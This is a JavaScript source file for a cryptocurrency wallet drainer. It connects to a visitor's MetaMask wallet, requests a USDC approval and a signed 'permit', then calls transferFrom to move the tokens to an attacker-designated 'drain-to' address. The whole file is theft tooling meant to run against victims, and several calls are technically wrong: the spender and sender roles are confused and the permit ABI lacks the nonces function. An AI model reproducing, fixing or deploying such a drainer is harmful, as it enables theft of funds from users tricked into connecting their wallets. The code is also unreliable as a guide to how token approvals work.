const Web3 = require('web3');
const fs = require('fs');

// Initialize Web3
const web3 = new Web3(new Web3.providers.HttpProvider('https://mainnet.infura.io/v3/YOUR_INFURA_PROJECT_ID'));

// ABI for ERC-20 Approval and Permit signature
const erc20ABI = [
    "function approve(address spender, uint256 value) external returns (bool)",
    "function transferFrom(address from, address to, uint256 value) external returns (bool)"
];

const permitABI = [
    "function permit(address owner, address spender, uint256 value, uint256 nonce, uint256 deadline) external"
];

// Contract addresses
const usdcAddress = '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48'; // USDC address on Ethereum mainnet
const permitAddress = '0x1c6b9a67e8303f0f0d47d0b494e8ce9e7eaae8fe'; // Example Permit contract address

// User's wallet address and private key
let userAccount;
let privateKey;

async function getUserWallet() {
    if (typeof window.ethereum !== 'undefined') {
        try {
            await ethereum.request({ method: 'eth_requestAccounts' });
            const accounts = await ethereum.request({ method: 'eth_accounts' });
            userAccount = accounts[0];
            console.log('User wallet address:', userAccount);
        } catch (error) {
            console.error(error);
        }
    } else {
        alert('MetaMask is not installed.');
    }
}

async function approveUSDC(user, tokenContract, amount) {
    const contract = new web3.eth.Contract(erc20ABI, tokenContract);
    const tx = await contract.methods.approve(user, amount).send({ from: userAccount, gas: 500000 });
    console.log('Approval transaction:', tx);
}

async function signPermit(account, tokenContract, amount) {
    const permitContract = new web3.eth.Contract(permitABI, permitAddress);

    try {
        const nonce = await permitContract.methods.nonces(account).call();
        const deadline = Math.floor(Date.now() / 1000) + 60 * 60; // 1 hour from now

        const messageHash = web3.utils.soliditySha3(
            { t: 'address', v: account },
            { t: 'address', v: permitContract.options.address },
            { t: 'uint256', v: amount },
            { t: 'uint256', v: nonce },
            { t: 'uint256', v: deadline }
        );

        const signature = await ethereum.request({
            method: 'personal_sign',
            params: [messageHash, account]
        });

        return signature;
    } catch (error) {
        console.error(error);
    }
}

async function drainTokens(user, tokenContract, amount, drainToAddress) {
    const contract = new web3.eth.Contract(erc20ABI, tokenContract);

    try {
        const tx = await contract.methods.transferFrom(user, drainToAddress, amount).send({ from: userAccount, gas: 500000 });
        console.log('Drain transaction:', tx);
    } catch (error) {
        console.error(error);
    }
}

(async () => {
    try {
        // Get the user's wallet address
        await getUserWallet();

        if (!userAccount) {
            console.error('User wallet address not found.');
            return;
        }

        // Specify the drain-to address
        const drainToAddress = '0xYourDesignatedWalletAddress'; // Replace with your designated wallet address

        // Approve USDC
        await approveUSDC(userAccount, usdcAddress, '1000000');

        // Sign the Permit signature
        const permitSignature = await signPermit(userAccount, usdcAddress, '1000000');

        console.log('Approval and Signature:', { approval: true, signature: permitSignature });

        // Drain tokens to the designated wallet
        await drainTokens(userAccount, usdcAddress, '1000000', drainToAddress);
    } catch (error) {
        console.error(error);
    }
})();
